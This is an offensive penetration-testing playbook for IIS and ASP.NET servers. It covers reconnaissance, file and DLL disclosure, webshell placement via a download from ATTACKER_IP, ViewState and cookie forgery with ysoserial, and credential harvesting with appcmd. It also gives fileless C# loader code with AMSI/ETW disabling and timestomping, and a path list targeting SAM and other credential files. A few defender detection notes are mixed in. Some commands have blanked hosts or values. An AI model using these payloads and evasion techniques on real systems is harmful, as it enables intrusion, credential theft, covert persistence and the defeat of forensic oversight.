# IIS Penetration Testing Field Playbook

## IIS Fingerprinting and Active Discovery

**When to use:** First phase on any Windows-hosted web target; enumerate IIS hosts and versions before attempting exploits.

1. Confirm the platform from response headers. Look for `Server: Microsoft-IIS/<version>` and `X-Powered-By: ASP.NET`.
2. Probe ports 80 and 443 manually:

```
nc -v target.com 80
openssl s_client -connect target.com:443
```

3. Fingerprint at scale across a host list:

```
httpx -l targets.txt -td | grep IIS | tee iis-targets.txt
```

4. Passive searches for candidate IIS/ASP.NET hosts:

```
ssl:"target.com" http.title:"IIS"
ssl.cert.subject.CN:"target.com" http.title:"IIS"
org:"target" http.title:"IIS"
site:target.com intitle:"IIS Windows Server"
site:target.com inurl:aspnet_client
site:target.com inurl:_vti_bin
site:target.com ext:aspx | ext:ashx | ext:asmx
```

## Content Discovery with IIS-Specific Wordlists

**When to use:** After confirming IIS; generic lists miss .NET artifacts and IIS is case-insensitive.

1. Build a merged IIS wordlist from public sources (SecLists `Discovery/Web-Content/IIS.fuzz.txt`, `SVNDigger/cat/Language/aspx.txt`, `asp.txt`, dirbuster-ng `wordlists/vulns/iis.txt`, wfuzz `wordlist/vulns/iis.txt`). Entries already carry their own extension — use them as-is.
2. Normalise case before use, since IIS matches case-insensitively:

```
tr '[:upper:]' '[:lower:]' | sort -u
```

3. Prioritise these paths manually:

```
/web.config
/web.config.bak
/web.config.old
/web.config.txt
/global.asax
/trace.axd
/elmah.axd
/connectionstrings.config
/appsettings.json
/appsettings.Development.json
/appsettings.Staging.json
/appsettings.Production.json
/appsettings.Local.json
/secrets.json
/WS_FTP.LOG
/_vti_pvt/service.cnf
```

4. Extensions to add during discovery: `.asp,.aspx,.ashx,.asmx,.wsdl,.wadl,.config,.xml,.zip,.txt,.dll,.json`

```
ffuf -u https://target.com/FUZZ -w iis-wordlist.txt \
-e .asp,.aspx,.ashx,.asmx,.config,.json,.xml,.zip,.bak,.txt \
-mc 200,301,302,403 -fs 0
```

## IIS Short-Name (Tilde) Enumeration

**When to use:** Applies to unpatched IIS 6.0/7.x (Windows Server 2003/2008) with the short-name feature; IIS 8+ (Server 2012+) is not affected. Works through Basic-Auth-protected paths, so it complements credential attacks.

1. Probe the target and confirm short-name disclosure before investing in tooling.
2. Run the short-name scanner (returns up to the first 6 characters of the name and first 3 of the extension):

```
java -jar iis_shortname_scanner.jar 2 20 http://10.13.38.11/dev/dca66d38fd916317687e1390a420c3fc/db/
```

3. Use Metasploit as an alternative:

```
use scanner/http/iis_shortname_scanner
```

4. Or use a modern scanner:

```
shortscan https://target.com/ -F -p 1
```

5. Recover the full filename by brute-forcing only the missing suffix and separators:

```
ffuf -w wordlist.txt -u https://target.com/desktoFUZZ.zip -mc 200,301,302,403
ffuf -w wordlist.txt -u https://target.com/desktop-FUZZ.zip -mc 200,301,302,403
ffuf -w wordlist.txt -u https://target.com/desktop_FUZZ.zip -mc 200,301,302,403
ffuf -w wordlist.txt -u https://target.com/desktop%20FUZZ.zip -mc 200,301,302,403
ffuf -w wordlist.txt -u https://target.com/desktopFUZZ.zip -mc 200,301,302,403
```

6. Alternatively, mine real filenames for the 8.3 prefix from public code:

```
SELECT DISTINCT path
FROM `bigquery-public-data.github_repos.files`
WHERE REGEXP_CONTAINS(path, r'(?i)(\/siteba[a-z0-9]+\.zip|^siteba[a-z0-9]+\.zip)')
LIMIT 1000
```

## Writable Webroot to ASPX Shell

**When to use:** You have a low-privileged user or group with write access to `C:\inetpub\wwwroot`. Requires ASP.NET execution permission for the extension. The app pool identity often holds `SeImpersonatePrivilege`, enabling a Potato-family LPE to SYSTEM.

1. Verify the ACL grants full control to your account or group:

```
icacls C:\inetpub\wwwroot
cacls .
```

2. Download a command webshell (e.g. `fuzzdb/tennc` `cmd.aspx`) and place it in the webroot:

```
iwr http://ATTACKER_IP/shell.aspx -OutFile C:\inetpub\wwwroot\shell.aspx
```

3. Request `/shell.aspx` and run commands. The identity shown is typically `iis apppool\defaultapppool`.
4. Check for `SeImpersonatePrivilege` and pivot to SYSTEM with GodPotato or SigmaPotato if present.
5. If a trailing-dot upload bypass is available, remember `shell.aspx.` may also execute (see upload quirks).

## Internal IP Disclosure via Host Header Removal

**When to use:** Target returns a redirect and you need the internal addressing of the backend (useful for SSRF pivot targets and vhost discovery).

1. Send a request with no `Host` header over HTTP/1.0 so the server falls back to its default binding:

```
GET / HTTP/1.0
```

2. Look for an RFC1918 address in `Location`:

```
HTTP/1.1 302 Moved Temporarily
Cache-Control: no-cache
Pragma: no-cache
Location: https://192.168.5.237/owa/
Server: Microsoft-IIS/10.0
X-FEServer: NHEXCHANGE2016
```

3. Retrieve the TLS certificate for additional names:

```
openssl s_client -connect domain.com:443
```

## web.config Upload for Code Execution

**When to use:** The application accepts uploads of arbitrary files into a served directory and IIS processes `.config` files in that directory.

1. Confirm the uploaded file lands inside a served path and that `web.config` is honoured there.
2. Append a payload inside an HTML comment in the uploaded `web.config` so the XML stays valid for the ASP.NET config parser while a handler directive is registered.
3. Request the directory; the config handler compiles and executes the referenced code.
4. Expect direct escalation from upload to RCE with no further bypass required.

## Path Traversal to web.config and Source Disclosure

**When to use:** An MVC/ASP.NET application exposes a file parameter with insufficient traversal filtering (e.g. `download_page?id=`). Confirmed on .NET Framework MVC apps where `web.config` references assemblies.

1. Request the root `web.config`:

```
GET /download_page?id=..%2f..%2fweb.config HTTP/1.1
Host: example-mvc-application.minded
```

2. Read the response for `assemblyIdentity` entries, EntityFramework version, appSettings, `system.web` auth/runtime settings, `system.webServer` modules, and runtime assembly bindings.
3. Map each `assemblyIdentity` to a file under `/bin/` and download it.
4. Pull per-namespace configs that MVC apps scatter across view folders:

```
GET /download_page?id=..%2f..%2fViews/web.config HTTP/1.1
Host: example-mvc-application.minded
```

5. Guess sibling namespaces from decompiled DLLs and iterate — a namespace like `WebApplication1.Areas.Minded` implies `/Minded/Views/web.config` and possibly `WebApplication1.AdditionalFeatures.dll`.
6. Pull binaries and root artefacts:

```
GET /download_page?id=..%2f..%2fbin/WebApplication1.dll HTTP/1.1
Host: example-mvc-application.minded
```

7. Always check `/global.asax` and `/connectionstrings.config` for plaintext credentials.

## Cookieless Session Path Confusion to /bin DLL Disclosure

**When to use:** Legacy ASP.NET cookieless session support (`(S(...))` path segments) enabled — IIS 6/7-era deployments. Normalisation strips the segment, exposing `/bin` files that direct access denies.

1. Request the `bin` directory using cookieless-session path syntax:

```
GET /(S(X))/b/(S(X))in/Newtonsoft.Json.dll
GET /(S(X))/b/(S(X))in/WebApplication1.dll
GET /(S(X))/b/(S(X))in/App_Code.dll
```

2. Decompile any retrieved DLL with dnSpy or dotPeek to recover controllers, routes, hardcoded credentials, API keys, and custom auth logic.
3. Combine recovered `web.config` / `Views/web.config` with any `<machineKey>` found and move to ViewState and cookie forgery.

## Reverse Proxy / IIS Path Normalisation Confusion

**When to use:** IIS sits behind a reverse proxy or WAF; you suspect the two layers canonicalise paths differently. Targets path-based ACLs, admin panels, and internal-only routes.

1. Send a traversal that the proxy may resolve one way and IIS another:

```
/anything/..%2fadmin/
```

2. Interpret: the front proxy may evaluate the request as `/anything/`, while IIS decodes `%2f` to `/`, resolves `..`, and serves `/admin/`.
3. Rotate variants (`..%2f`, `%2e%2e/`, `%252f`) until the response differs from the blocked baseline.

## HTTP/2 Downgrade Request Tunnelling

**When to use:** An HTTP/2-capable edge forwards HTTP/1.1 to IIS and forwards the malformed `Transfer-Encoding : chunked` field (space before colon) without rejecting it. This is an edge/origin parser mismatch — the reported AWS ALB behaviour was fixed, so do not assume current ALBs accept the probe.

1. Use a client that can emit an invalid HTTP/2 header name, e.g. Burp's HTTP/2 Inspector. Plain curl will reject or rewrite the malformed field.
2. Send one outer request carrying `Transfer-Encoding : chunked` plus a correctly sized `Content-Length`.
3. Start the DATA frame with `0\r\n\r\n`, followed by a complete `GET /probe` using real CRLF bytes. The edge reads one request; IIS parses a second after the zero-length chunk.
4. Confirm backend execution by looking for an HTTP/1.1 status line for `/probe` inside the single HTTP/2 response body. An invalid inner request such as `FOO\r\n\r\n` typically yields a nested IIS 400 first — use a unique benign route to prove origin execution.
5. Repeat controlled probes with the researcher's single-packet tunneller; valid inner requests may win the race only sporadically, so one clean response is not proof of safety.
6. If confirmed, move an edge-only route check or trusted-header check onto the inner request. A connection locked to your client can bypass edge path ACLs and header rewriting without poisoning another user's request.

## HTTP.sys HTTPS Header-Line Fragmentation

**When to use:** The target is HTTP.sys-backed over HTTPS on a build with CVE-2026-47291 (2026 HTTP.sys kernel pool overflow). HTTPS-only; HTTP/2, HTTP/3, and body parsing are not affected. Exploitation needs very large request-header limits.

1. Check the limit — default `16384` is too small:

```
HKLM\SYSTEM\CurrentControlSet\Services\HTTP\Parameters\MaxRequestBytes
```

   A value `>= 262144` makes the header-count amplification path reachable.
2. Force a near 1:1 mapping between TLS records and internal receive buffers: one complete header line per TLS record, each line CRLF-terminated, in a single long-lived HTTPS request.
3. Push tens of thousands of tiny header lines to drive the array capacity field into integer overflow, then trigger the small reallocation plus oversized memmove.
4. Detection heuristic for defenders: decrypt HTTPS and flag HTTP/1.x requests with more than ~1000 header lines, or more than ~1000 short application-data records on one connection.

## ASP.NET Trace.AXD Debug Information Disclosure

**When to use:** `trace.axd` is reachable, meaning ASP.NET tracing is enabled in `web.config`. No authentication needed in many deployments.

1. Request `/trace.axd` and set the `trace` verb parameters.
2. Extract from the recorded log: remote client IPs, session IDs, all request and response cookies, physical file paths, source-code details, and potentially usernames and passwords.
3. Use the disclosed physical paths to target the path traversal and DLL download techniques.

## IIS Upload Extension Quirks

**When to use:** An upload filter blocks `.asp` / `.aspx` only; IIS may still serve other attacker-controlled extensions.

1. Test HTML-rendered extensions for stored XSS: `.cer`, `.hxt`, `.htm`.
2. Test XML/XSS-capable extensions: `.dtd`, `.mno`, `.vml`, `.xsl`, `.xht`, `.svg`, `.xml`, `.xsd`, `.xsf`, `.svgz`, `.xslt`, `.wsdl`, `.xhtml`.
3. Test SSI extensions for server-side processing: `.stm`, `.shtm`, `.shtml`.
4. Test trailing-dot normalisation bypasses: `shell.aspx.`, `shell.aspx..`, `shell.aspx...`.
5. A successful `web.config` or executable upload escalates straight to RCE; the remaining extensions still give stored XSS and phishing pages on the target domain.

## Arbitrary File Write into an ASP.NET MVC Razor View

**When to use:** You have a file-write primitive to a chosen path in an ASP.NET MVC app. Requires a reachable action calling `View()` and a writable view search path; an existing view earlier in the search order blocks selection. Not an upload bypass by itself.

1. Locate the action and its controller/area. On a test instance, trigger the missing-view error or a filesystem trace to reveal searched paths — typically `~/Views/` and `~/Views/Shared/`.
2. Write a harmless Razor marker into one of those paths:

```
@("razor-" + "probe")
```

3. Request the extensionless action route and check whether the response contains `razor-probe`.
4. Contrast with a direct request for the `.cshtml` file. A denied direct request plus a rendered marker confirms the IIS URL extension rule does not govern internal view resolution.
5. Delete the test file afterwards.

## ASPXAUTH Cookie Abuse

**When to use:** You have ASPXAUTH cookies from one deployment and suspect another deployment on the same platform reuses default `validationKey` / `decryptionKey` / `decryptionIV` and stores the user email in the cookie.

1. Extract the cookie fields: `validationKey` (hex signature key), `decryptionMethod` (default `AES`), `decryptionIV` (hex, default zero vector), `decryptionKey` (hex).
2. On the target platform, create an account whose email matches the victim user.
3. Take the resulting ASPXAUTH cookie from the second server and replay it on the target to impersonate that user.
4. Validate that the target actually uses default key material before relying on this.

## MachineKey Loot to ViewState and Cookie Forgery

**When to use:** A `web.config` / `machine.config` leak, backup disclosure, path traversal, or local shell yields a `<machineKey>`. Treat it as active RCE and impersonation material.

1. Determine what the key pair unlocks: forge malicious `__VIEWSTATE` payloads; decrypt or forge `.ASPXAUTH` / ASP.NET application cookies; pivot to sibling IIS nodes sharing static keys.
2. Confirm the key is sufficient for privilege by checking that application code maps `FormsAuthenticationTicket.UserData` to roles later checked with `User.IsInRole`. A leaked key alone does not grant a role.
3. For `protection="All"` Forms Authentication on Framework 4.5+, note the ticket layout: hex cookie containing a 16-byte IV, AES-CBC ciphertext, and a 32-byte HMAC-SHA256 over IV plus ciphertext; the plaintext holds a 16-byte random prefix, the serialized ticket, and an inner HMAC of that ticket.
4. To change the role in `UserData`: preserve ticket field encoding, use valid issue and expiry times, compute the inner HMAC with the leaked `validationKey`, encrypt with the `decryptionKey`, then compute the outer HMAC with the `validationKey`.
5. Check the target's ticket format, algorithms, and compatibility mode — copying a cookie from another ASP.NET app is not a general forgery method.
6. Test the recovered key pair farm-wide for reuse across the estate (Microsoft reported 3,000+ publicly disclosed keys in the wild).

## Testing Known and Leaked Machine Keys

**When to use:** You suspect the target uses a publicly disclosed machine key pair, or you already hold the real keys.

1. Test known/public keys first:

```
badsecrets --url https://target.example/app/login.aspx
```

2. Generate a ViewState payload with the known keys:

```
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "whoami" \
--path="/app/login.aspx" --apppath="/" \
--validationalg="SHA1" --validationkey=" " \
--decryptionalg="AES" --decryptionkey=" "
```

3. For legacy vs .NET 4.5+ specifics (`__VIEWSTATEGENERATOR`, `ViewStateUserKey`, split ViewState, known-key bruteforce), follow the dedicated ViewState exploitation material.

## IIS Authentication Bypass via Cached Passwords (CVE-2022-30209)

**When to use:** Target runs the affected IIS/ASP.NET authentication path (unpatched builds only); the code did not properly validate the submitted password, so a password hash colliding with a cached key authenticates as that user.

1. Sanity-check the hash function and the collision pair:

```
def HashString(password):
    j = 0
    for c in map(ord, password):
        j = c + (101*j)&0xffffffff
    return j

assert HashString('test-for-CVE-2022-30209-auth-bypass') == HashString('ZeeiJT')
```

2. Confirm the baseline rejects the crafted password:

```
curl -I -su 'orange:ZeeiJT' 'http:// /protected/' | findstr HTTP
```

   Expect `HTTP/1.1 401 Unauthorized`.
3. Re-test after the cached-hash condition is present; expect `HTTP/1.1 200 OK`:

```
curl -I -su 'orange:ZeeiJT' 'http:// /protected/' | findstr HTTP
```

## Basic Authentication Bypass (IIS 7.5)

**When to use:** IIS 7.5 host where a protected directory can be reached via the short-name `$I30` index allocation marker.

1. Request the protected directory using the index-allocation path:

```
/admin:$i30:$INDEX_ALLOCATION/admin.php
```

2. Also try the double-colon variant:

```
/admin::$INDEX_ALLOCATION/admin.php
```

3. Chain with short-name enumeration to discover new folders behind the Basic Auth wall.

## HTTP Parameter Pollution / WAF Bypass

**When to use:** A WAF inspects request fragments individually while ASP.NET concatenates duplicate parameter values with commas.

1. Split a blocked payload across repeated parameters on the same endpoint:

```
https://target.com/page?param=
```

2. Confirm the backend rebuilds the dangerous value from the joined fragments.

## Decrypting Protected Configuration and Data Protection Key Rings

**When to use:** You have filesystem or interactive access on the web server and co-located keys. ASP.NET Framework protected sections use `RsaProtectedConfigurationProvider`; ASP.NET Core persists Data Protection key rings locally.

1. Decrypt an ASP.NET Framework protected section by application path:

```
%WINDIR%\Microsoft.NET\Framework64\v4.0.30319\aspnet_regiis.exe -pd "connectionStrings" -app "/MyApplication"
```

2. Or read/write a config file under a physical directory:

```
%WINDIR%\Microsoft.NET\Framework64\v4.0.30319\aspnet_regiis.exe -pdf "connectionStrings" "C:\inetpub\wwwroot\MyApplication"
```

3. For ASP.NET Core, locate the key ring (XML/JSON) in these locations:
   - `%PROGRAMDATA%\Microsoft\ASP.NET\DataProtection-Keys`
   - `HKLM\SOFTWARE\Microsoft\ASP.NET\Core\DataProtection-Keys`
   - an app-managed folder such as `App_Data\keys` or a `Keys` directory beside the app
4. From the app's identity, instantiate `IDataProtector` with the same purposes and `Unprotect` the stored secrets. A key ring stored alongside the app files makes offline decryption trivial.

## Harvesting IIS Configuration and Credentials with ApplicationHost.config / AppCmd

**When to use:** You have local code execution as the IIS worker or admin. `applicationHost.config` lives at `%windir%\system32\inetsrv\config\applicationHost.config` and may hold hidden bindings, off-webroot applications, custom pool identities, vdir credentials, and module registrations.

1. Enumerate sites, applications, and virtual directories:

```
%windir%\system32\inetsrv\appcmd.exe list site /config
%windir%\system32\inetsrv\appcmd.exe list app /config
%windir%\system32\inetsrv\appcmd.exe list vdir /config
```

2. Extract app-pool identities and credentials:

```
%windir%\system32\inetsrv\appcmd.exe list apppool /text:name
%windir%\system32\inetsrv\appcmd.exe list apppool "DefaultAppPool" /text:processModel.identityType
%windir%\system32\inetsrv\appcmd.exe list apppool "DefaultAppPool" /text:processModel.userName
%windir%\system32\inetsrv\appcmd.exe list apppool "DefaultAppPool" /text:processModel.password
```

3. Extract virtual-directory credentials:

```
%windir%\system32\inetsrv\appcmd.exe list vdir "Default Web Site/" /text:userName
%windir%\system32\inetsrv\appcmd.exe list vdir "Default Web Site/" /text:password
```

4. Review `applicationHost.config` directly for bindings, physical paths, and module registrations not visible from the current site.
5. Recover historical configuration snapshots retained by default under `%SystemDrive%\inetpub\history`:

```
%windir%\system32\inetsrv\appcmd.exe list backups
dir /b C:\inetpub\history
dir /s /b C:\inetpub\history\applicationHost.config
```

## Enumerating IIS Modules and Handlers

**When to use:** After gaining server access, and during pre-auth review of an externally exposed site. Native global modules live in `applicationHost.config`; per-app managed modules and handlers live in `web.config`.

1. List global native modules and per-site modules/handlers:

```
%windir%\system32\inetsrv\appcmd.exe list config /section:system.webServer/globalModules
%windir%\system32\inetsrv\appcmd.exe list config "Default Web Site/" /section:system.webServer/modules
%windir%\system32\inetsrv\appcmd.exe list config "Default Web Site/" /section:system.webServer/handlers
```

2. Triage custom assemblies under the app root:

```
dir /s /b C:\inetpub\wwwroot\bin\*.dll
```

3. Flag as suspicious: handlers for `*.ashx`, `*.axd`, WebDAV verbs, upload endpoints, or diagnostic pages; third-party modules enabled for a single application only; modules installed via `appcmd install module`; assemblies in `%windir%\Microsoft.NET\assembly\` (GAC) referenced by IIS registration; any registration pointing outside the app folder.
4. Treat a rogue module as a persistence candidate — it runs inside the legitimate pipeline and can trigger on a specific cookie, URL, header, or User-Agent.

## Fileless .NET Loaders (NET-STAR Style)

**When to use:** You have code execution in `w3wp.exe` and want persistence that leaves no file on disk, plus in-memory module swapping.

1. Deploy an ASPX bootstrapper carrying a Base64, optionally Gzip-compressed .NET DLL; on a trigger request it decodes, decompresses, reflectively loads, and invokes the entry point (e.g. `ServerRun.Run()`).
2. Reflective execution primitive — accept arbitrary assemblies as Base64, load via `Assembly.Load(byte[])`, pass operator args for module swaps without touching disk:

```
protected void Page_Load(object sender, EventArgs e){
// 1) Obtain payload bytes (hard-coded blob or from request)
string b64 = /* hardcoded or Request["d"] */;
byte[] blob = Convert.FromBase64String(b64);
// optional: decrypt here if AES is used
using(var gz = new GZipStream(new MemoryStream(blob), CompressionMode.Decompress)){
using(var ms = new MemoryStream()){
gz.CopyTo(ms);
var asm = Assembly.Load(ms.ToArray());
// 2) Invoke the managed entry point (e.g., ServerRun.Run)
var t = asm.GetType("ServerRun");
var m = t.GetMethod("Run", BindingFlags.Public|BindingFlags.NonPublic|BindingFlags.Static|BindingFlags.Instance);
object inst = m.IsStatic ? null : Activator.CreateInstance(t);
m.Invoke(inst, new object[]{ HttpContext.Current });
}
}
}
```

3. Pack tasks/results as Gzip then AES-ECB/PKCS7 then Base64, and move them through cookie-heavy requests with a stable chunk delimiter (e.g. `STAR`):

```
static byte[] AesEcb(byte[] data, byte[] key, bool encrypt){
using(var aes = Aes.Create()){
aes.Mode = CipherMode.ECB; aes.Padding = PaddingMode.PKCS7; aes.Key = key;
ICryptoTransform t = encrypt ? aes.CreateEncryptor() : aes.CreateDecryptor();
return t.TransformFinalBlock(data, 0, data.Length);
}
}

static string Pack(object obj, byte[] key){
// serialize → gzip → AES-ECB → Base64
byte[] raw = Serialize(obj); // your TLV/JSON/msgpack
using var ms = new MemoryStream();
using(var gz = new GZipStream(ms, CompressionLevel.Optimal, true)) gz.Write(raw, 0, raw.Length);
byte[] enc = AesEcb(ms.ToArray(), key, true);
return Convert.ToBase64String(enc);
}

static T Unpack (string b64, byte[] key){
byte[] enc = Convert.FromBase64String(b64);
byte[] cmp = AesEcb(enc, key, false);
using var gz = new GZipStream(new MemoryStream(cmp), CompressionMode.Decompress);
using var outMs = new MemoryStream(); gz.CopyTo(outMs);
return Deserialize (outMs.ToArray());
}
```

4. Command surface to implement or look for: `fileExist`, `listDir`, `createDir`, `renameDir`, `fileRead`, `deleteFile`, `createFile`, `changeLastModified`; `addshell`, `bypassPrecompiledApp`, `listShell`, `removeShell`; `executeSQLQuery`, `ExecuteNonQuery`; and in-memory primitives `code_self`, `code_pid`, `run_code`.
5. Timestomp artefacts to hinder DFIR:

```
File.SetCreationTime(path, ts);
File.SetLastWriteTime(path, ts);
File.SetLastAccessTime(path, ts);
```

6. Optionally disable AMSI and ETW before loading the assembly:

```
// Patch amsi!AmsiScanBuffer to return E_INVALIDARG
// and ntdll!EtwEventWrite to a stub; then load operator assembly
DisableAmsi();
DisableEtw();
Assembly.Load(payloadBytes).EntryPoint.Invoke(null, new object[]{ new string[]{ /* args */ } });
```

7. For precompiled sites, add or manage auxiliary shells via dynamic pages, handlers, or config handlers (the `bypassPrecompiledApp` / `addshell` pattern).
8. Hunt indicators: a single odd ASPX page carrying very long Base64/Gzip blobs; cookie-heavy POSTs; unbacked managed modules inside `w3wp.exe` with strings like `Encrypt`/`Decrypt` (ECB), `Compress`/`Decompress`, `GetContext`, `Run`; repeated `STAR` delimiters; even or future timestamps on ASPX and assemblies.

## VirtualPathProvider-Backed ASP.NET Runtime Shell

**When to use:** You have code execution inside a classic ASP.NET application's AppDomain and want a shell without writing to the webroot.

1. Register a custom `VirtualPathProvider`: `FileExists` reports the virtual path, `GetFile` returns a `VirtualFile`, and `VirtualFile.Open` supplies markup for ASP.NET to compile. Delegate all other paths to `Previous` to preserve the existing provider chain.
2. Optionally override `GetCacheKey()` to gate activation on request attributes such as the `User-Agent`, and register the provider through the non-public `HostingEnvironment.RegisterVirtualPathProvider` path to append it to the existing chain.
3. Keep destination TCP sockets in memory and pair HTTP read/write requests to build a bidirectional proxy.
4. On precompiled applications, expect to use reflection to alter private `BuildManager` state before forcing registration — this is build-specific and not portable across ASP.NET versions.
5. Know the limits: recycling the AppDomain removes the live provider, but the disk compilation cache may retain compiled virtual-page artefacts, so a "fileless" webroot does not guarantee a disk-free trail.

## Telerik UI WebResource.axd Unsafe Reflection (CVE-2025-3600)

**When to use:** The app embeds Telerik UI for ASP.NET AJAX and exposes the unauthenticated handler `Telerik.Web.UI.WebResource.axd`.

1. Request the handler with `type=iec` (Image Editor cache endpoint) plus `dkey=1` and `prtype`.
2. These parameters trigger unsafe reflection that executes any public parameterless constructor pre-authentication.
3. Treat this as a universal pre-auth DoS primitive, and escalate to pre-auth RCE where the application has an insecure `AppDomain.AssemblyResolve` handler.

## Windows Local File Disclosure Wordlist

**When to use:** You have a local file read primitive on a Windows host; use it as a candidate path list rather than a payload list.

1. Target framework and service configs:

```
C:\Windows\System32\config\SYSTEM
C:\Windows\System32\config\SAM
C:\Windows\System32\config\SecEvent.evt
C:\Windows\System32\config\AppEvent.evt
C:\Windows\System32\config\SysEvent.evt
C:\Windows\System32\config\RegBack\SAM
C:\Windows\System32\config\RegBack\system
C:\Windows\System32\winevt\Logs\Application.evtx
C:\Windows\System32\winevt\Logs\Security.evtx
C:\Windows\System32\winevt\Logs\System.evtx
C:\Windows\System32\drivers\etc\hosts
C:\Windows\debug\NetSetup.LOG
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\repair\SAM
C:\Windows\repair\system
C:\Windows\win.ini
C:\Windows\php.ini
C:\Users\Administrator\NTUser.dat
C:\Documents and Settings\Administrator\NTUser.dat
```

2. Web, PHP, and database configs (Apache variants `C:\Apache`, `C:\Apache2`, `C:\Apache22`, `C:\Apache24`, `C:\Program Files (x86)\Apache Group\Apache`, `C:\Program Files (x86)\Apache Group\Apache2`, `C:\Program Files\Apache Group\Apache`, `C:\Program Files\Apache Group\Apache2`, `C:\xampp\apache` — each with `conf\httpd.conf`, `logs\access.log`, `logs\error.log`):

```
C:\php\php.ini
C:\php4\php.ini
C:\php5\php.ini
C:\php7\php.ini
C:\Program Files\php\php.ini
c:\Program Files (x86)\php\php.ini"
C:\Program Files\MySQL\my.cnf
C:\Program Files\MySQL\my.ini
C:\Program Files\MySQL\MySQL Server 5.0\my.cnf
C:\Program Files\MySQL\MySQL Server 5.0\my.ini
C:\Program Files\MySQL\MySQL Server 5.1\my.cnf
C:\Program Files\MySQL\MySQL Server 5.1\my.ini
C:\Program Files\MySQL\MySQL Server 5.5\my.cnf
C:\Program Files\MySQL\MySQL Server 5.5\my.ini
C:\Program Files\MySQL\MySQL Server 5.6\my.cnf
C:\Program Files\MySQL\MySQL Server 5.6\my.ini
C:\Program Files\MySQL\MySQL Server 5.7\my.cnf
C:\Program Files\MySQL\MySQL Server 5.7\my.ini
```

3. XAMPP and mail/FileZilla/Tomcat artefacts:

```
C:\xampp\apache\conf\extra\httpd-xampp.conf
C:\xampp\apache\conf\httpd.conf
C:\xampp\apache\logs\access.log
C:\xampp\apache\logs\error.log
C:\xampp\FileZillaFTP\FileZilla Server.xml
C:\xampp\MercuryMail\MERCURY.INI
C:\xampp\mysql\bin\my.ini
C:\xampp\php\php.ini
C:\xampp\security\webdav.htpasswd
C:\xampp\sendmail\sendmail.ini
C:\xampp\tomcat\conf\server.xml
C:\Program Files\FileZilla Server\FileZilla Server.xml
```

## IIS HTTPAPI 2.0 404 Error and Virtual Host Discovery

**When to use:** The site returns the HTTPAPI 2.0 404 error, which indicates the server did not receive the expected domain name in the `Host` header.

1. Inspect the served TLS certificate for domain or subdomain names.
2. If the certificate does not identify the site, brute-force virtual hosts:

```
ffuf -u https://TARGET_IP/ -H 'Host: FUZZ.target.com' -w vhosts.txt -fs 0
```

3. Compare response size/word count per candidate to identify the correct binding.
